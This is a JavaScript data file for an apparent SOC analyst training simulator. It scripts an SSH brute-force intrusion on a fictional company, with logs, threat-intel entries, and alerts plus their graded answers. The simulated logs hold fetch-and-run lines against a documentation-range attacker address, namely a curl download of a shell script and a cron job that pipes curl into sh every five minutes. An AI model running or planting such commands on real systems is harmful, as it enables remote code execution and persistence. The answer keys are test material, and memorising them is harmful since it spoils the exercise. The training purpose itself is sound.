import { parseClock } from '../lib/time'

// ---------------------------------------------------------------------------
// Scenario 1: SSH brute force on the customer portal (Nova Trading LLC)
// Everything here is scripted, so every run behaves the same way.
// Times (`at`, `t`) are sim seconds from the start of the shift.
// ---------------------------------------------------------------------------

const ATK = '203.0.113.77' // documentation range: not a real address
const PAYLOAD_URL = `http://${ATK}:8080/u.sh`
const DROPPER_MD5 = '9f2c4be1d07a3a58c61e4f0b7d3a82e6'

function buildSshLogs() {
  const logs = []
  const push = (t, host, source, msg) => logs.push({ t, host, source, msg })

  // Before the shift: normal activity
  push(-1740, 'web-01', 'auth.log', 'sshd[1180]: Accepted publickey for ci-bot from 10.10.30.8 port 42118 ssh2')
  push(-1738, 'web-01', 'auth.log', 'sshd[1180]: pam_unix(sshd:session): session opened for user ci-bot(uid=1002)')
  push(-600, 'web-01', 'auth.log', 'sshd[1950]: Accepted publickey for ci-bot from 10.10.30.8 port 42330 ssh2')

  // a1: background scanner
  push(8, 'web-01', 'auth.log', 'sshd[2188]: Failed password for root from 198.51.100.9 port 40822 ssh2')
  push(9, 'web-01', 'auth.log', 'sshd[2188]: Connection closed by authenticating user root 198.51.100.9 port 40822 [preauth]')

  // a2: authorised netcat on the QA box
  push(19, 'qa-test-02', 'auth.log', 'sudo: dev.sami : TTY=pts/1 ; PWD=/home/dev.sami ; USER=root ; COMMAND=/usr/bin/apt install -y ncat nmap')
  push(20, 'qa-test-02', 'process', 'ps: pid=4412 user=dev.sami cmd="nc -l 8000" parent=bash tty=pts/1')

  // a3/a4: brute force from the attacker
  push(48, 'web-01', 'auth.log', `sshd[2290]: Invalid user oracle from ${ATK} port 40087`)
  const users = ['oracle', 'admin', 'test', 'ubuntu', 'postgres', 'git', 'user', 'guest', 'ftpuser', 'root']
  const real = new Set(['ubuntu', 'root'])
  for (let i = 0; i < 46; i += 1) {
    const u = users[i % users.length]
    const t = 49 + i * 0.7
    const port = 40100 + i * 13
    const who = real.has(u) ? u : `invalid user ${u}`
    push(t, 'web-01', 'auth.log', `sshd[${2300 + i}]: Failed password for ${who} from ${ATK} port ${port} ssh2`)
  }

  // a5: admin typo from the jump host (benign)
  push(96, 'web-01', 'auth.log', 'sshd[2461]: Failed password for admin.ops from 10.10.10.5 port 50122 ssh2')
  push(99, 'web-01', 'auth.log', 'sshd[2461]: Failed password for admin.ops from 10.10.10.5 port 50122 ssh2')
  push(106, 'web-01', 'auth.log', 'sshd[2471]: Accepted password for admin.ops from 10.10.10.5 port 50140 ssh2')
  push(106, 'web-01', 'auth.log', 'sshd[2471]: pam_unix(sshd:session): session opened for user admin.ops(uid=1005)')
  push(130, 'web-01', 'auth.log', 'sudo: admin.ops : TTY=pts/2 ; PWD=/home/admin.ops ; USER=root ; COMMAND=/usr/bin/apt-get upgrade -y')

  // a12 (hard): admin laptop typo
  push(58, 'it-ws-02', 'Security', 'EventID 4625: An account failed to log on. Account: admin.ops. Logon type: 2 (interactive). Reason: bad password')
  push(60, 'it-ws-02', 'Security', 'EventID 4625: An account failed to log on. Account: admin.ops. Logon type: 2 (interactive). Reason: bad password')
  push(62, 'it-ws-02', 'Security', 'EventID 4625: An account failed to log on. Account: admin.ops. Logon type: 2 (interactive). Reason: bad password')
  push(70, 'it-ws-02', 'Security', 'EventID 4624: An account was successfully logged on. Account: admin.ops. Logon type: 2 (interactive)')

  // a13 (hard): scan
  push(122, 'web-01', 'network', `suricata: [1:2009358:6] ET SCAN Nmap Scripting Engine User-Agent Detected {TCP} 198.51.100.23:51733 -> 10.10.20.15:443`)

  // a6: attacker finds a valid account
  const dep = [104, 110, 117, 123, 129, 134]
  dep.forEach((t, i) => {
    push(t, 'web-01', 'auth.log', `sshd[${2520 + i}]: Failed password for deploy from ${ATK} port ${52000 + i * 9} ssh2`)
  })
  push(138, 'web-01', 'auth.log', `sshd[2540]: Accepted password for deploy from ${ATK} port 52114 ssh2`)
  push(138, 'web-01', 'auth.log', 'sshd[2540]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)')

  // a7: privilege escalation
  push(166, 'web-01', 'auth.log', 'sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash')
  push(166, 'web-01', 'auth.log', 'sudo: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)')

  // payload download and persistence
  push(171, 'web-01', 'audit.log', `auditd: EXECVE user=deploy uid=0 cmd="curl -s ${PAYLOAD_URL} -o /tmp/.u.sh"`)
  push(172, 'web-01', 'network', `netflow: 10.10.20.15:51310 -> ${ATK}:8080 TCP established bytes_out=412 bytes_in=3187`)
  push(176, 'web-01', 'audit.log', 'auditd: EXECVE user=deploy uid=0 cmd="chmod +x /tmp/.u.sh"')
  push(178, 'web-01', 'audit.log', 'auditd: EXECVE user=deploy uid=0 cmd="/tmp/.u.sh"')
  push(184, 'web-01', 'syscheck', `ossec-syscheckd: File '/etc/cron.d/sysupdate' added. size=78 md5=${DROPPER_MD5} owner=root who-data=deploy`)
  push(184, 'web-01', 'syscheck', `ossec-syscheckd: Content of '/etc/cron.d/sysupdate': */5 * * * * root curl -s ${PAYLOAD_URL} | sh`)

  // a9: scheduled deployment (benign)
  push(198, 'web-01', 'auth.log', 'sshd[2610]: Accepted publickey for ci-bot from 10.10.30.8 port 42901 ssh2')
  push(203, 'web-01', 'syscheck', "ossec-syscheckd: Integrity checksum changed for '/var/www/portal/version.txt' who-data=ci-bot process=rsync job=deploy#4821")

  // a10: vulnerability finding
  push(216, 'hr-ws-04', 'vulnerability', 'vulnerability-detector: Google Chrome 130.0.6723.92 affected (severity: Medium). Fixed in 131.0.6778.85')

  // a11: callback to the attacker
  push(235, 'web-01', 'network', `suricata: [1:2024001:3] ET MALWARE Suspicious outbound HTTP to flagged host {TCP} 10.10.20.15:51322 -> ${ATK}:8080`)

  return logs.sort((a, b) => a.t - b.t)
}

const ALL = ['easy', 'medium', 'hard']
const MED_UP = ['medium', 'hard']
const HARD = ['hard']

const sshBruteForce = {
  id: 'ssh-brute-force',
  available: true,
  title: 'SSH brute force on the customer portal',
  summary:
    'Overnight, an outside address starts guessing SSH passwords on the public web server. Some of tonight’s alerts are the attack. Others are normal maintenance.',
  company: 'Nova Trading LLC',
  startClock: '02:14:00',
  duration: 240,
  mitre: [
    'T1110 Brute force',
    'T1078 Valid accounts',
    'T1548 Abuse elevation control',
    'T1053 Scheduled task or job',
    'T1105 Ingress tool transfer',
  ],
  hosts: [
    { name: 'web-01', ip: '10.10.20.15', os: 'Ubuntu 22.04', role: 'Customer portal (public)', criticality: 'Critical', note: 'Ports 22 and 443 open to the internet. Password login is enabled on SSH.' },
    { name: 'ci-02', ip: '10.10.30.8', os: 'Ubuntu 22.04', role: 'Build server', criticality: 'High', note: 'Deploys to web-01 as ci-bot, using SSH keys.' },
    { name: 'qa-test-02', ip: '10.10.40.12', os: 'Ubuntu 22.04', role: 'QA test machine', criticality: 'Low', note: 'Change CHG-1042 approved for tonight, 02:00 to 04:00: network service testing by dev.sami.' },
    { name: 'hr-ws-04', ip: '10.10.50.24', os: 'Windows 11', role: 'HR workstation', criticality: 'Medium', note: 'Used by the HR team. Patched monthly.' },
    { name: 'jump-01', ip: '10.10.10.5', os: 'Ubuntu 22.04', role: 'IT admin jump host', criticality: 'High', note: 'Admins connect from here. Overnight patch window runs 02:00 to 05:00.' },
    { name: 'it-ws-02', ip: '10.10.10.21', os: 'Windows 11', role: 'IT admin laptop', criticality: 'Medium', note: 'Used by admin.ops during patch windows.' },
    { name: 'fw-edge', ip: '10.10.0.1', os: 'Firewall', role: 'Edge firewall', criticality: 'Critical', note: 'Block actions are applied here.' },
  ],
  accounts: [
    { name: 'deploy', kind: 'Service account', note: 'CI deployments. Expected: key-based login from 10.10.30.8 only. Password login enabled, no MFA, sudo without a password.' },
    { name: 'ci-bot', kind: 'Service account', note: 'Runs scheduled deployments from ci-02 using SSH keys.' },
    { name: 'admin.ops', kind: 'IT administrator', note: 'Works overnight during patch windows, usually from jump-01.' },
    { name: 'dev.sami', kind: 'Developer', note: 'Owner of change CHG-1042 on qa-test-02.' },
    { name: 'root', kind: 'System', note: 'Direct root login over SSH is not expected from the internet.' },
  ],
  intel: {
    [ATK]: {
      verdict: 'malicious',
      headline: 'Known SSH brute-force source',
      details: ['Reported 1,284 times in the last 90 days', 'Categories: SSH brute force, port scan', 'Hosting provider: ExampleHost B.V. (Netherlands)', 'First seen 2026-11-02', 'Not on any Nova Trading allow-list'],
    },
    '198.51.100.9': {
      verdict: 'suspicious',
      headline: 'Low-confidence internet scanner',
      details: ['Reported 3 times in the last 90 days', 'Category: generic scanning', 'No malware or botnet association'],
    },
    '198.51.100.23': {
      verdict: 'suspicious',
      headline: 'Opportunistic scanner',
      details: ['Reported 11 times in the last 90 days', 'Category: web scanning', 'No link to any known intrusion'],
    },
    '10.10.10.5': {
      verdict: 'benign',
      headline: 'jump-01, IT admin jump host',
      details: ['Internal address on the admin allow-list', 'Overnight admin logins are normal during patch windows'],
    },
    '10.10.10.21': {
      verdict: 'benign',
      headline: 'it-ws-02, IT admin laptop',
      details: ['Internal address on the admin allow-list'],
    },
    '10.10.30.8': {
      verdict: 'benign',
      headline: 'ci-02, build server',
      details: ['Deploys to web-01 as ci-bot using SSH keys', 'Deploy job #4821 is scheduled for tonight'],
    },
    deploy: {
      verdict: 'suspicious',
      headline: 'Service account for CI deployments',
      details: ['Expected logins: key-based, from 10.10.30.8 only', 'Password login is enabled on web-01', 'No MFA. Sudo works without a password', 'Last legitimate login: 4 days ago from 10.10.30.8'],
    },
    'ci-bot': {
      verdict: 'benign',
      headline: 'Service account for scheduled deployments',
      details: ['Logs in with SSH keys from 10.10.30.8', 'Runs deploy jobs overnight'],
    },
    'admin.ops': {
      verdict: 'benign',
      headline: 'IT operations administrator',
      details: ['Normal logins from jump-01 and it-ws-02', 'Working the 02:00 to 05:00 patch window tonight'],
    },
    'dev.sami': {
      verdict: 'benign',
      headline: 'Developer, owner of change CHG-1042',
      details: ['CHG-1042: network service testing on qa-test-02', 'Window: 02:00 to 04:00 tonight', 'Approved by IT Ops'],
    },
    root: {
      verdict: 'unknown',
      headline: 'Built-in administrator account',
      details: ['Direct root SSH login from the internet is not expected'],
    },
    oracle: {
      verdict: 'unknown',
      headline: 'No such account on web-01',
      details: ['Common default username used in password-guessing lists'],
    },
    [DROPPER_MD5]: {
      verdict: 'malicious',
      headline: 'Cron dropper (41 of 72 engines)',
      details: ['Family: Linux/CronDropper.A', 'Behaviour: downloads and runs a remote shell script every 5 minutes'],
    },
    [PAYLOAD_URL]: {
      verdict: 'malicious',
      headline: 'Payload delivery URL',
      details: ['Serves a shell script that installs a cryptominer', `Hosted on ${ATK}, the same address as the SSH brute force`],
    },
    '/etc/cron.d/sysupdate': {
      verdict: 'suspicious',
      headline: 'Not part of the web-01 baseline',
      details: ['No such file on the approved image', 'The name imitates a system update job'],
    },
    '/var/www/portal/version.txt': {
      verdict: 'benign',
      headline: 'Release marker file',
      details: ['Rewritten by every deployment'],
    },
  },
  alerts: [
    {
      id: 'a1', at: 8, rule: '5503', level: 5, levels: ALL, weight: 1,
      title: 'PAM: user login failed',
      host: 'web-01', agent: '001', srcIp: '198.51.100.9', user: 'root',
      summary: 'One failed SSH login for root from an external address.',
      raw: 'Dec 14 02:14:08 web-01 sshd[2188]: Failed password for root from 198.51.100.9 port 40822 ssh2',
      observables: [{ type: 'ip', value: '198.51.100.9' }, { type: 'user', value: 'root' }],
      evidence: ['198.51.100.9'],
      keyTerms: ['198.51.100.9', 'scanner', 'single', 'one attempt', 'one failed', 'noise', 'background'],
      hint: 'One failed login. How many events did this address produce? The Logs tab can tell you.',
      truth: { verdict: 'fp', severity: null, required: [], optional: ['block-ip'] },
      explain: 'A single failed root login from an internet address is background noise on any server exposed to SSH. The address has only 3 reports and no malware link. No action is needed.',
      lesson: 'Count the events before you react. One failure is noise. Forty-six is an attack.',
    },
    {
      id: 'a2', at: 22, rule: '100051', level: 7, levels: ALL, weight: 1,
      title: 'Netcat listening for incoming connections',
      host: 'qa-test-02', agent: '004', srcIp: null, user: 'dev.sami',
      summary: 'dev.sami started a netcat listener on port 8000.',
      raw: 'Dec 14 02:14:22 qa-test-02 ossec: output: \'process list\': 4412 dev.sami nc -l 8000',
      observables: [{ type: 'user', value: 'dev.sami' }],
      evidence: ['dev.sami'],
      keyTerms: ['chg-1042', 'change', 'approved', 'authorized', 'authorised', 'maintenance', 'qa', 'dev.sami'],
      hint: 'Netcat is a classic attacker tool. Check the Assets tab for approved changes on this host.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'dev.sami started netcat on qa-test-02 during approved change CHG-1042 (02:00 to 04:00). Netcat is an attacker favourite, but here it is an authorised test on a low-criticality QA machine.',
      lesson: 'Check the change calendar and the asset notes before you treat a risky tool as an attack.',
    },
    {
      id: 'a3', at: 48, rule: '5710', level: 5, levels: ALL, weight: 1,
      title: 'sshd: attempt to log in with a non-existent user',
      host: 'web-01', agent: '001', srcIp: ATK, user: 'oracle',
      summary: `A login attempt for the user “oracle”, which does not exist, from ${ATK}.`,
      raw: `Dec 14 02:14:48 web-01 sshd[2290]: Invalid user oracle from ${ATK} port 40087`,
      observables: [{ type: 'ip', value: ATK }, { type: 'user', value: 'oracle' }],
      evidence: [ATK],
      keyTerms: [ATK, 'known', 'malicious', 'reputation', 'brute', 'reported', 'probe'],
      hint: 'Look this address up in the Enrichment tab.',
      truth: { verdict: 'tp', severity: 'medium', required: ['block-ip'], optional: ['escalate'] },
      explain: `The first probe of the attack. On its own it looks minor, but ${ATK} is a known brute-force source, so this is the start of malicious activity.`,
      lesson: 'Enrichment turns a vague event into a decision. A single probe from a known bad address is worth blocking.',
    },
    {
      id: 'a4', at: 84, rule: '5712', level: 10, levels: ALL, weight: 1.5,
      title: 'sshd: brute force trying to get access to the system',
      host: 'web-01', agent: '001', srcIp: ATK, user: null,
      summary: `46 failed SSH logins from ${ATK} in about 33 seconds, across ten different usernames.`,
      raw: `Dec 14 02:15:24 web-01 ossec: Rule 5712 fired (frequency 46 in 33s): sshd: brute force trying to get access to the system. srcip=${ATK}`,
      observables: [{ type: 'ip', value: ATK }],
      evidence: [ATK],
      keyTerms: [ATK, 'brute', 'failed', '46', 'password', 'block', 'attack'],
      hint: 'Compare the number of failures with how long they took.',
      truth: { verdict: 'tp', severity: 'high', required: ['block-ip', 'escalate'], optional: [] },
      explain: 'An automated password-guessing run. Blocking the source stops this wave, and escalating matters because the attacker is still trying.',
      lesson: 'Isolating web-01 here would have taken the customer portal offline for a login attempt that has not succeeded yet.',
    },
    {
      id: 'a5', at: 100, rule: '5716', level: 5, levels: ALL, weight: 1,
      title: 'sshd: authentication failed',
      host: 'web-01', agent: '001', srcIp: '10.10.10.5', user: 'admin.ops',
      summary: 'Two failed password logins for admin.ops from the IT jump host.',
      raw: 'Dec 14 02:15:40 web-01 sshd[2461]: Failed password for admin.ops from 10.10.10.5 port 50122 ssh2',
      observables: [{ type: 'ip', value: '10.10.10.5' }, { type: 'user', value: 'admin.ops' }],
      evidence: ['10.10.10.5'],
      keyTerms: ['10.10.10.5', 'jump', 'admin.ops', 'typo', 'patch', 'maintenance', 'internal', 'success'],
      hint: 'Who is 10.10.10.5? Check Enrichment, then look at what happened after the failures in Logs.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'Two typos followed by a successful login, from the IT jump host, during the overnight patch window. This is an admin doing their job.',
      lesson: 'Blocking an internal admin host to react to two typos would lock IT out in the middle of maintenance.',
    },
    {
      id: 'a6', at: 140, rule: '5715', level: 3, levels: ALL, weight: 3,
      title: 'sshd: authentication success',
      host: 'web-01', agent: '001', srcIp: ATK, user: 'deploy',
      summary: `A successful SSH login for deploy from ${ATK}.`,
      raw: `Dec 14 02:16:20 web-01 sshd[2540]: Accepted password for deploy from ${ATK} port 52114 ssh2`,
      observables: [{ type: 'ip', value: ATK }, { type: 'user', value: 'deploy' }],
      evidence: [ATK, 'deploy'],
      keyTerms: [ATK, 'deploy', 'brute', 'compromised', 'success', 'password', 'key-based', 'service account'],
      hint: 'A successful login looks normal by itself. Which address is it from, and what happened just before?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'block-ip', 'reset-account'], optional: ['isolate-host'] },
      explain: `The attacker is in. After several guesses against the deploy account, the same address that brute-forced the server logged in with a password. deploy should only log in with a key from 10.10.30.8.`,
      lesson: 'Wazuh rated this level 3, because a successful login is normally harmless. Correlated with the brute force, it became the most important alert of the night.',
    },
    {
      id: 'a7', at: 168, rule: '5402', level: 3, levels: ALL, weight: 2,
      title: 'Successful sudo to ROOT executed',
      host: 'web-01', agent: '001', srcIp: null, user: 'deploy',
      summary: 'deploy opened a root shell with sudo.',
      raw: 'Dec 14 02:16:46 web-01 sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash',
      observables: [{ type: 'user', value: 'deploy' }],
      evidence: ['deploy'],
      keyTerms: ['deploy', 'root', 'sudo', 'privilege', 'escalation', 'attacker', 'compromised'],
      hint: 'Who is deploy, and where did this session start?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'reset-account'], optional: ['isolate-host'] },
      explain: 'The attacker used passwordless sudo to get a root shell 28 seconds after logging in. Full control of web-01.',
      lesson: 'Routine events become critical when they follow a compromise. Check who is doing it and how the session started.',
    },
    {
      id: 'a8', at: 186, rule: '554', level: 5, levels: ALL, weight: 2,
      title: 'File added to the system',
      host: 'web-01', agent: '001', srcIp: null, user: 'deploy',
      summary: 'A new file, /etc/cron.d/sysupdate, was created by a root process started by deploy.',
      raw: `Dec 14 02:17:04 web-01 ossec-syscheckd: File '/etc/cron.d/sysupdate' added. size=78 md5=${DROPPER_MD5} who-data=deploy content: */5 * * * * root curl -s ${PAYLOAD_URL} | sh`,
      observables: [
        { type: 'file', value: '/etc/cron.d/sysupdate' },
        { type: 'hash', value: DROPPER_MD5 },
        { type: 'url', value: PAYLOAD_URL },
      ],
      evidence: [DROPPER_MD5],
      keyTerms: ['cron', 'persistence', 'sysupdate', 'curl', 'payload', 'every 5', 'isolate', 'malicious'],
      hint: 'Read the file content in the raw log. What would that cron job do every five minutes?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'isolate-host'], optional: ['reset-account'] },
      explain: 'A cron job that downloads and runs a script from the attacker’s server every 5 minutes. This is persistence: the attacker keeps access even if the account is reset.',
      lesson: 'Resetting the password is not enough once persistence is planted. The host has to be contained and cleaned.',
    },
    {
      id: 'a9', at: 205, rule: '550', level: 7, levels: MED_UP, weight: 1,
      title: 'Integrity checksum changed',
      host: 'web-01', agent: '001', srcIp: '10.10.30.8', user: 'ci-bot',
      summary: '/var/www/portal/version.txt was modified by ci-bot.',
      raw: "Dec 14 02:17:25 web-01 ossec-syscheckd: Integrity checksum changed for '/var/www/portal/version.txt' who-data=ci-bot process=rsync job=deploy#4821",
      observables: [
        { type: 'ip', value: '10.10.30.8' },
        { type: 'user', value: 'ci-bot' },
        { type: 'file', value: '/var/www/portal/version.txt' },
      ],
      evidence: ['10.10.30.8'],
      keyTerms: ['ci-bot', 'deploy', 'scheduled', 'ci-02', '10.10.30.8', 'job', 'release', 'expected'],
      hint: 'Compare the account and the source address with the ones used in the attack.',
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'ci-bot’s scheduled deployment (job #4821) updated the release marker. Key-based login from ci-02, exactly as expected. Note that this is ci-bot, not deploy.',
      lesson: 'File changes on a compromised host are not all malicious. Look at who, from where, and how.',
    },
    {
      id: 'a10', at: 218, rule: '23505', level: 7, levels: MED_UP, weight: 1,
      title: 'Vulnerability detected: Google Chrome',
      host: 'hr-ws-04', agent: '007', srcIp: null, user: null,
      summary: 'Chrome 130.0.6723.92 is out of date (severity: Medium). A fixed version is available.',
      raw: 'Dec 14 02:17:38 hr-ws-04 vulnerability-detector: Google Chrome 130.0.6723.92 affected (severity: Medium). Fixed in 131.0.6778.85',
      observables: [],
      evidence: [],
      keyTerms: ['patch', 'update', 'chrome', 'vulnerab', 'not an attack', 'ticket', 'out of date'],
      hint: 'Is this an attack, or a maintenance task?',
      truth: { verdict: 'fp', severity: null, required: ['patch-ticket'], optional: [] },
      explain: 'A real but low-risk finding: Chrome is out of date on an HR workstation. It is not an attack on the network, but it is worth a patch ticket.',
      lesson: 'Not every alert is an incident. Route vulnerabilities to patching instead of escalating them.',
    },
    {
      id: 'a11', at: 236, rule: '86601', level: 10, levels: ALL, weight: 2,
      title: 'Suricata: outbound connection to a flagged host',
      host: 'web-01', agent: '001', srcIp: ATK, user: null, ipLabel: 'Destination IP',
      summary: `web-01 opened a connection to ${ATK} on port 8080.`,
      raw: `Dec 14 02:17:56 web-01 suricata: [1:2024001:3] ET MALWARE Suspicious outbound HTTP to flagged host {TCP} 10.10.20.15:51322 -> ${ATK}:8080`,
      observables: [{ type: 'ip', value: ATK }, { type: 'url', value: PAYLOAD_URL }],
      evidence: [ATK],
      keyTerms: [ATK, 'outbound', 'c2', 'callback', 'payload', 'cron', 'beacon', 'same ip'],
      hint: 'Where else have you seen this address tonight?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'block-ip'], optional: ['isolate-host', 'reset-account'] },
      explain: `web-01 is talking to the attacker’s server. It fetched the payload at 02:16:51, and the cron job will call back every five minutes.`,
      lesson: 'The same address appearing in a brute force, a login and an outbound connection is the thread that ties the incident together.',
    },
    {
      id: 'a12', at: 64, rule: '60122', level: 5, levels: HARD, weight: 1,
      title: 'Windows: logon failure, bad password',
      host: 'it-ws-02', agent: '008', srcIp: '10.10.10.21', user: 'admin.ops', ipLabel: 'Workstation IP',
      summary: 'Three failed interactive logons for admin.ops on the IT admin laptop.',
      raw: 'Dec 14 02:15:04 it-ws-02 WinEvtLog: Security: AUDIT_FAILURE(4625): admin.ops: Logon type 2: bad password',
      observables: [{ type: 'ip', value: '10.10.10.21' }, { type: 'user', value: 'admin.ops' }],
      evidence: ['admin.ops'],
      keyTerms: ['admin.ops', 'it-ws-02', 'typo', 'patch', 'maintenance', 'interactive', 'success'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: [] },
      explain: 'admin.ops mistyped a password at the IT admin laptop, then logged on successfully eight seconds later. It is an interactive logon, on a trusted machine, during the patch window.',
      lesson: 'Failed logons followed by a success from the same person, in context, are usually human error.',
    },
    {
      id: 'a13', at: 122, rule: '86600', level: 6, levels: HARD, weight: 1,
      title: 'Suricata: Nmap scripting engine detected',
      host: 'web-01', agent: '001', srcIp: '198.51.100.23', user: null,
      summary: 'A web scan against web-01 on port 443 from 198.51.100.23.',
      raw: 'Dec 14 02:16:02 web-01 suricata: [1:2009358:6] ET SCAN Nmap Scripting Engine User-Agent Detected {TCP} 198.51.100.23:51733 -> 10.10.20.15:443',
      observables: [{ type: 'ip', value: '198.51.100.23' }],
      evidence: ['198.51.100.23'],
      keyTerms: ['198.51.100.23', 'scan', 'scanner', 'background', 'noise', 'internet', 'nmap'],
      hint: null,
      truth: { verdict: 'fp', severity: null, required: [], optional: ['block-ip'] },
      explain: 'Opportunistic internet scanning. It is unrelated to the SSH attack: different address, different service, no follow-up activity.',
      lesson: 'Do not link alerts just because they hit the same host at the same time. Check that the details actually match.',
    },
  ],
}

sshBruteForce.logs = buildSshLogs()


// ---------------------------------------------------------------------------
// Tutorial: a short guided shift that teaches the workstation
// ---------------------------------------------------------------------------
const T_SCAN = '198.51.100.50'
const T_ATK = '192.0.2.44'

const tutorial = {
  id: 'tutorial',
  tutorial: true,
  available: true,
  title: 'Your first shift (guided)',
  summary: 'Three alerts and step-by-step instructions. Learn the queue, the Logs, Enrichment and Assets tabs, and how to make and save a decision. Start here.',
  company: 'Harbor Books Ltd',
  startClock: '09:00:00',
  duration: 420,
  mitre: ['T1110 Brute force', 'T1078 Valid accounts'],
  hosts: [
    { name: 'app-01', ip: '10.0.5.10', os: 'Ubuntu 22.04', role: 'Online store (public)', criticality: 'High', note: 'Ports 22 and 443 are open to the internet. Admins log in with passwords.' },
    { name: 'fw-edge', ip: '10.0.0.1', os: 'Firewall', role: 'Edge firewall', criticality: 'Critical', note: 'Block actions are applied here.' },
  ],
  accounts: [
    { name: 'webadmin', kind: 'Administrator', note: 'Manages the online store. Normally logs in from the office, 10.0.9.4, during working hours.' },
    { name: 'root', kind: 'System', note: 'Direct root login from the internet is not expected.' },
  ],
  intel: {
    [T_SCAN]: { verdict: 'suspicious', headline: 'Low-confidence internet scanner', details: ['Reported 4 times in the last 90 days', 'Category: generic scanning', 'No malware or botnet link'] },
    [T_ATK]: { verdict: 'malicious', headline: 'Known SSH brute-force source', details: ['Reported 960 times in the last 90 days', 'Category: SSH brute force', 'Not on any Harbor Books allow-list'] },
    webadmin: { verdict: 'suspicious', headline: 'Administrator account', details: ['Expected login: from 10.0.9.4 (office) during working hours', 'Last normal login: yesterday 17:42 from the office'] },
    root: { verdict: 'unknown', headline: 'Built-in administrator account', details: ['Direct root SSH login from the internet is not expected'] },
  },
  logs: [
    { t: 3, host: 'app-01', source: 'auth.log', msg: `sshd[901]: Failed password for root from ${T_SCAN} port 40111 ssh2` },
    { t: 4, host: 'app-01', source: 'auth.log', msg: `sshd[901]: Connection closed by authenticating user root ${T_SCAN} port 40111 [preauth]` },
    ...Array.from({ length: 24 }, (_, i) => ({
      t: 12 + i * 0.5, host: 'app-01', source: 'auth.log',
      msg: `sshd[${950 + i}]: Failed password for ${i % 3 === 0 ? 'invalid user ' : ''}${['admin', 'test', 'webadmin', 'user'][i % 4]} from ${T_ATK} port ${41000 + i * 7} ssh2`,
    })),
    { t: 25, host: 'app-01', source: 'auth.log', msg: `sshd[990]: Accepted password for webadmin from ${T_ATK} port 41190 ssh2` },
    { t: 25, host: 'app-01', source: 'auth.log', msg: 'sshd[990]: pam_unix(sshd:session): session opened for user webadmin(uid=1001)' },
  ],
  alerts: [
    {
      id: 't1', at: 3, rule: '5503', level: 5, levels: ALL, weight: 1,
      title: 'PAM: user login failed',
      host: 'app-01', agent: '001', srcIp: T_SCAN, user: 'root',
      summary: 'One failed SSH login for root from an external address.',
      raw: `Dec 14 09:00:03 app-01 sshd[901]: Failed password for root from ${T_SCAN} port 40111 ssh2`,
      observables: [{ type: 'ip', value: T_SCAN }, { type: 'user', value: 'root' }],
      evidence: [T_SCAN],
      keyTerms: [T_SCAN, 'scanner', 'single', 'one', 'noise', 'background'],
      hint: 'Count how many events this address produced. The Logs tab will show you.',
      truth: { verdict: 'fp', severity: null, required: [], optional: ['block-ip'] },
      explain: 'One failed login from an internet address is background noise. The address has only 4 reports and no malware link. No action is needed.',
      lesson: 'Count the events before you react. One failure is noise. Twenty-four is an attack.',
    },
    {
      id: 't2', at: 14, rule: '5712', level: 10, levels: ALL, weight: 1.5,
      title: 'sshd: brute force trying to get access to the system',
      host: 'app-01', agent: '001', srcIp: T_ATK, user: null,
      summary: `24 failed SSH logins from ${T_ATK} in 12 seconds, across several usernames.`,
      raw: `Dec 14 09:00:24 app-01 ossec: Rule 5712 fired (frequency 24 in 12s): sshd: brute force trying to get access to the system. srcip=${T_ATK}`,
      observables: [{ type: 'ip', value: T_ATK }],
      evidence: [T_ATK],
      keyTerms: [T_ATK, 'brute', 'failed', '24', 'password', 'block', 'attack'],
      hint: 'Look up the address in Enrichment, then compare the number of failures with how long they took.',
      truth: { verdict: 'tp', severity: 'high', required: ['block-ip', 'escalate'], optional: [] },
      explain: 'An automated password-guessing run from a known bad address. Blocking the source stops this wave, and escalating matters because the attacker is still trying.',
      lesson: 'A burst of failures from one address in seconds is a machine, not a person.',
    },
    {
      id: 't3', at: 26, rule: '5715', level: 3, levels: ALL, weight: 3,
      title: 'sshd: authentication success',
      host: 'app-01', agent: '001', srcIp: T_ATK, user: 'webadmin',
      summary: `A successful SSH login for webadmin from ${T_ATK}.`,
      raw: `Dec 14 09:00:25 app-01 sshd[990]: Accepted password for webadmin from ${T_ATK} port 41190 ssh2`,
      observables: [{ type: 'ip', value: T_ATK }, { type: 'user', value: 'webadmin' }],
      evidence: [T_ATK, 'webadmin'],
      keyTerms: [T_ATK, 'webadmin', 'brute', 'compromised', 'success', 'same ip', 'office'],
      hint: 'A successful login looks normal by itself. Which address is it from, and what happened just before?',
      truth: { verdict: 'tp', severity: 'critical', required: ['escalate', 'block-ip', 'reset-account'], optional: ['isolate-host'] },
      explain: `The attacker is in. The address that brute-forced the server logged in as webadmin, who should only log in from the office at 10.0.9.4.`,
      lesson: 'Wazuh rated this level 3, because a successful login is normally harmless. Combined with the brute force, it is the most important alert of the shift.',
    },
  ],
}

const comingSoon = [
  {
    id: 'web-sqli',
    available: false,
    title: 'SQL injection against the web store',
    summary: 'Tell an attempt from a successful injection by reading the web server responses.',
  },
  {
    id: 'malware-drop',
    available: false,
    title: 'Malicious file dropped in a monitored folder',
    summary: 'A file scan flags a download. Decide whether the automatic clean-up worked.',
  },
]

export const scenarios = [tutorial, sshBruteForce, ...comingSoon]

// Scenarios the user imported from a JSON file. Kept in memory here and saved by lib/customScenarios.
let customList = []
export const setCustomScenarios = (list) => { customList = list }
export const getCustomScenarios = () => customList
export const allScenarios = () => [...scenarios, ...customList]
export const getScenario = (id) => allScenarios().find((s) => s.id === id)
export const startSeconds = (scenario) => parseClock(scenario.startClock)

export function alertsFor(scenario, difficulty) {
  return scenario.alerts.filter((a) => a.levels.includes(difficulty)).sort((a, b) => a.at - b.at)
}

export const DIFFICULTY = {
  easy: { label: 'Easy', blurb: 'Nine alerts, with a hint on each one.' },
  medium: { label: 'Medium', blurb: 'Eleven alerts, no hints.' },
